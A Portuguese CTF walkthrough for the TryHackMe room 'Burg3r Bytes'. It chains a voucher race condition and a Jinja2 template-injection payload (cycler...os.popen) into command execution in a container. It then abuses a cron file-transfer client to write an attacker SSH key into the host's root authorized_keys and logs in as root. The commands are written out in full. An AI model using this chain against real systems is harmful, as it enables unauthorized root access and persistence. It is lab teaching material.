# Burg3r Bytes

Sala: [TryHack3M: Burg3r Bytes](https://tryhackme.com/room/burg3rbytes)

Inicie a **Lab Machine** e use a Kali local conectada à VPN. Substitua o IP pelos dados da sua instância:

```bash
export IP=<IP_DA_SALA>
nmap -Pn -sT -sV -p22,80 "$IP"
```

O serviço HTTP usa Python/Werkzeug e oferece uma loja com carrinho, voucher e recibo. A flag da aplicação está no contêiner; a outra está no host que hospeda o contêiner.

## Tarefa 1, pergunta 1 - What is the web app flag?

Adicione o item `TRYHACK3M` ao carrinho, abra `/checkout` e observe o formulário. O voucher `TRYHACK3M` pode ser usado para cobrir a compra se duas requisições forem enviadas quase ao mesmo tempo. Mantenha o mesmo cookie de sessão e o token CSRF do formulário nas duas requisições. O script original [burg3r_receipt.py](scripts/burg3r_receipt.py) automatiza essa etapa e testa um comando simples:

```bash
python3 scripts/burg3r_receipt.py "http://$IP" --command id
```

Ele devolve o caminho `/receipt/...`. Para verificar o problema manualmente, use `name={{7*7}}` na URL do recibo. Se o certificado da compra exibir `49`, o servidor está interpretando esse valor com Jinja2. A partir daí, `cycler.__init__.__globals__.os.popen(...)` permite ler arquivos no contêiner:

```bash
python3 scripts/burg3r_receipt.py "http://$IP" \
  --command 'id; ls -la; cat flag.txt'
```

O conteúdo de `flag.txt` retornado pelo recibo é a primeira resposta.

Resposta: `THM{Try...}`

## Tarefa 1, pergunta 2 - What is the host flag?

A listagem de `/app` mostra `Dockerfile` e o diretório `cron`. Leia a tarefa agendada e o cliente que ela executa:

```bash
python3 scripts/burg3r_receipt.py "http://$IP" \
  --command 'cat /app/cron/crontab; ls -la /app/cron; sed -n "1,180p" /app/cron/client_py.py'
```

O cron chama `client_py.py` contra `172.17.0.1:69`, o endereço do host na rede Docker. O cliente assina pedidos de leitura com `client.key`, decifra as respostas e também implementa `put_file()` para gravar arquivos. As chaves `client.key` e `client.crt` estão no diretório `cron`; a chave pública do servidor, necessária para `put_file()`, pode ser obtida pela própria função de leitura. Faça uma cópia do cliente, troque o arquivo solicitado de `site.db` para `server.crt` e execute-o:

```bash
python3 scripts/burg3r_receipt.py "http://$IP" --command \
  'cd /app/cron && cp client_py.py get_server.py && sed -i s/site.db/server.crt/ get_server.py && python3 get_server.py 172.17.0.1 69 && ls -l server.crt'
```

Crie um par de chaves SSH de teste na sua máquina. Copie a chave pública para `/root/.ssh/authorized_keys` **dentro do contêiner** pelo mesmo acesso Jinja2:

```bash
ssh-keygen -q -t ed25519 -N '' -f burger_key
PUB=$(cat burger_key.pub)
python3 scripts/burg3r_receipt.py "http://$IP" --command \
  "mkdir -p /root/.ssh; printf '%s\n' '$PUB' > /root/.ssh/authorized_keys"
```

Como `client_py.py` carrega `server.crt` do diretório atual, `put_file()` pode transmitir esse arquivo para `/root/.ssh/authorized_keys` no host. Execute pelo acesso Jinja2 o seguinte comando Python **dentro do contêiner**:

```bash
python3 scripts/burg3r_receipt.py "http://$IP" --command \
  "cd /app/cron && python3 -c \"import client_py; client_py.put_file(b'/root/.ssh/authorized_keys', b'netascii')\" 172.17.0.1 69"
```

Confirme a mensagem `File sent successfully`. Em seguida, use a chave privada correspondente para entrar no SSH do host e procure o arquivo da flag em `/root`:

```bash
ssh -i burger_key root@"$IP" 'id; ls -la /root; cat /root/*.txt'
```

O arquivo de prova em `/root` do host resolve a segunda pergunta; confirme `id` para distinguir o host do contêiner.

Resposta: `THM{Try...}`

## Arquivos auxiliares

- [burg3r_receipt.py](scripts/burg3r_receipt.py) - Processa os dados do recibo usados na investigação.

[Voltar à série](README.md)
